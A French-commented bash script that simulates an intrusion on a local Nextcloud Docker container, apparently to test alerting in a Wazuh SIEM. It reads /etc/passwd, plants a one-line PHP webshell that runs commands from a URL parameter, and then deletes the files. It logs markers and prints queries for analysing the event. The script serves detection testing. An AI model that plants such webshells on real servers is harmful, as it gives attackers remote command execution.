#!/bin/bash

# Configuration
INCIDENT_ID="TAAF-2025-001"
TIMESTAMP=$(date +%Y-%m-%d_%H-%M-%S)
CONTAINER="taaf_nextcloud"

# Couleurs
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m'

echo "════════════════════════════════════════════════════"
echo -e "${RED}🔴 DÉBUT SIMULATION $INCIDENT_ID${NC}"
echo "════════════════════════════════════════════════════"
echo "Timestamp: $TIMESTAMP"
echo "Conteneur cible: $CONTAINER"
echo ""

# ✅ MARQUEUR DANS LE CONTENEUR
docker exec $CONTAINER bash -c "echo '=== SIMULATION TAAF-2025-001 DÉBUT ===' >> /tmp/incident.log"
logger -p local0.crit "SIMULATION TAAF-2025-001 - Début attaque - $TIMESTAMP"
echo -e "${YELLOW}[MARQUEUR]${NC} Début de simulation"
sleep 3

# ÉTAPE 1 : Reconnaissance
echo ""
echo -e "${YELLOW}[ÉTAPE 1/5]${NC} Reconnaissance - Identification utilisateur"
docker exec $CONTAINER bash -c "whoami"
sleep 3

# ÉTAPE 2 : Reconnaissance système
echo ""
echo -e "${YELLOW}[ÉTAPE 2/5]${NC} Reconnaissance - Lecture /etc/passwd"
docker exec $CONTAINER cat /etc/passwd | head -n 5
sleep 3

# ÉTAPE 3 : Création backdoor config
echo ""
echo -e "${YELLOW}[ÉTAPE 3/5]${NC} Persistance - Création fichier malveillant dans /config"
docker exec $CONTAINER touch /var/www/html/config/malicious.php
echo "Fichier créé: /var/www/html/config/malicious.php"
sleep 3

# ÉTAPE 4 : Déploiement webshell
echo ""
echo -e "${YELLOW}[ÉTAPE 4/5]${NC} Persistance - Déploiement webshell dans /data"
docker exec $CONTAINER bash -c "echo '<?php system(\$_GET[\"cmd\"]); ?>' > /var/www/html/data/admin.cloud.af/files/shell.php"
echo "Webshell déployé: /var/www/html/data/admin.cloud.af/files/shell.php"
sleep 3

# ÉTAPE 5 : Nettoyage traces
echo ""
echo -e "${YELLOW}[ÉTAPE 5/5]${NC} Nettoyage - Suppression des fichiers créés"
docker exec $CONTAINER rm -f /var/www/html/config/malicious.php
docker exec $CONTAINER rm -f /var/www/html/data/admin.cloud.af/files/shell.php
echo "Fichiers supprimés"
sleep 2

# ✅ MARQUEUR DANS LE CONTENEUR
docker exec $CONTAINER bash -c "echo '=== SIMULATION TAAF-2025-001 FIN ===' >> /tmp/incident.log"
logger -p local0.crit "SIMULATION TAAF-2025-001 - Fin attaque - $TIMESTAMP"

echo ""
echo "════════════════════════════════════════════════════"
echo -e "${GREEN}🟢 FIN SIMULATION $INCIDENT_ID${NC}"
echo "════════════════════════════════════════════════════"
echo ""
echo -e "${GREEN}📊 RAPPORT D'INCIDENT:${NC}"
echo "   ID: $INCIDENT_ID"
echo "   Timestamp: $TIMESTAMP"
echo "   Durée: ~20 secondes"
echo ""
echo -e "${GREEN}🔍 Commandes Wazuh pour analyse:${NC}"
echo ""
echo "1. Filtrer les incidents TAAF:"
echo "   ${YELLOW}rule.groups: \"taaf_incident\"${NC}"
echo ""
START_TIME=$(date -d '2 minutes ago' '+%Y-%m-%dT%H:%M:%S')
END_TIME=$(date '+%Y-%m-%dT%H:%M:%S')
echo "2. Période de l'incident:"
echo "   ${YELLOW}timestamp: [$START_TIME TO $END_TIME]${NC}"
echo ""
